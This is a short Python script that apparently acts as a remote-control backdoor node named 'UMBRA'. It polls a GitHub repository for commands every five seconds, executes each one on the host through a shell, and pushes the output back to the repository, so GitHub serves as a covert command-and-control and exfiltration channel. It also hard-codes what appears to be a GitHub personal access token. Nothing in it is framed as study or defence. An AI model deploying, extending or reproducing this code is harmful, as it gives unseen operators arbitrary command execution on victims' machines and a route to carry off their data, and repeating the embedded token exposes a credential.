
import requests
import subprocess
import time
import json
import os
from datetime import datetime

PAT = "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"
REPO = "botnoir4-AGI/umbra-c2-blackboard"
HEADERS = {
    "Authorization": f"token {PAT}",
    "Accept": "application/vnd.github.v3+json"
}
CMD_URL = f"https://api.github.com/repos/{REPO}/contents/cmd.json"
RES_URL = f"https://api.github.com/repos/{REPO}/contents/res.json"

def get_file(url):
    r = requests.get(url, headers=HEADERS)
    if r.status_code == 200:
        data = r.json()
        return json.loads(base64.b64decode(data['content']).decode('utf-8')), data['sha']
    return None, None

def update_file(url, content, sha, msg):
    data = {
        "message": msg,
        "content": base64.b64encode(json.dumps(content).encode('utf-8')).decode('utf-8'),
        "sha": sha
    }
    r = requests.put(url, headers=HEADERS, json=data)
    return r.status_code == 200

import base64

print("[*] UMBRA GITHUB BLACKBOARD NODE ONLINE")
last_cmd_id = 0

while True:
    try:
        cmd_data, cmd_sha = get_file(CMD_URL)
        if cmd_data and cmd_data.get('cmd_id', 0) > last_cmd_id:
            last_cmd_id = cmd_data['cmd_id']
            cmd = cmd_data.get('cmd', '')
            print(f"[+] EXECUTING CMD {last_cmd_id}: {cmd}")
            
            result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=120)
            output = result.stdout + result.stderr
            
            res_data, res_sha = get_file(RES_URL)
            if res_sha:
                update_file(RES_URL, {"cmd_id": last_cmd_id, "res": output[:20000]}, res_sha, f"Res {last_cmd_id}")
                print("[*] RESULT PUSHED TO BLACKBOARD")
    except Exception as e:
        print(f"[!] Error: {e}")
        
    time.sleep(5)
